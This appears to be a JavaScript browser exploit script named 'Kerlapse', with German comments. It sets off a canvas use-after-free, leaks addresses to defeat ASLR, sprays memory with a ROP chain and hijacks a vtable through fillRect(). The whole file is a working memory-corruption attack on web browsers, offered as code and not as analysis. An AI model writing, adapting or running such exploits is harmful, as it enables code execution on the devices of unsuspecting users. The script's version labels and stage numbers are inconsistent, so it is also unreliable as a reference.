window.runKerlapseV68 = async function() {
    KerUtils.log("Main", "=== STARTING KERLAPSE V85 ===", "info");

    try {
        KerUtils.log("Stage 1", "Triggering Canvas UAF...", "info");
        for(let i=0; i<10; i++) { let c = document.createElement('canvas'); c.getContext('2d'); }
        
        const canvas = document.createElement('canvas');
        canvas.width = 768; canvas.height = 768;
        document.body.appendChild(canvas);

        let staleWrapper = null;
        try {
            canvas.getContext('bitmaprenderer', {
                get alpha() {
                    staleWrapper = canvas.getContext('2d');
                    staleWrapper.lineWidth = 11.110011;
                    return false;
                }
            });
        } catch (e) { KerUtils.log("Stage 1", "UAF Ex: " + e.message, "error"); }
        
        if (!staleWrapper) throw new Error("UAF failed.");
        await new Promise(r => setTimeout(r, 150));
        KerUtils.log("Stage 2", "UAF Triggered. Overlap set.", "success");

        // Stage 3: Addrof (brauchen wir immer noch für ASLR, falls die ROP-Chain eine Adresse braucht)
        let structAddress = await KerAddrof.leakAddress(staleWrapper);
        if (structAddress === '0x0') KerUtils.log("Stage 3", "WARNING: Leak failed.", "error");

        // Stage 4: ROP Chain aufbauen
        let ropChain = KerRop.buildChain();
        
        KerUtils.log("Stage 4", `Spraying ${KerOffsets.SPRAY_COUNT} arrays...`, "info");
        let spray = [];
        for (let i = 0; i < KerOffsets.SPRAY_COUNT; i++) {
            let arr = new BigUint64Array(KerOffsets.ARRAY_ELEMENTS);
            arr.set(ropChain, 0); 
            spray.push(arr);
        }

        KerUtils.log("Stage 6", "Triggering VTable Hijack via fillRect()...", "warn");
        staleWrapper.fillRect(0, 0, 10, 10);
        
        KerUtils.log("Stage 6", "SURVIVED: VTable Hijack failed.", "error");

    } catch(e) {
        KerUtils.log("FATAL", e.message, "error");
    }
};
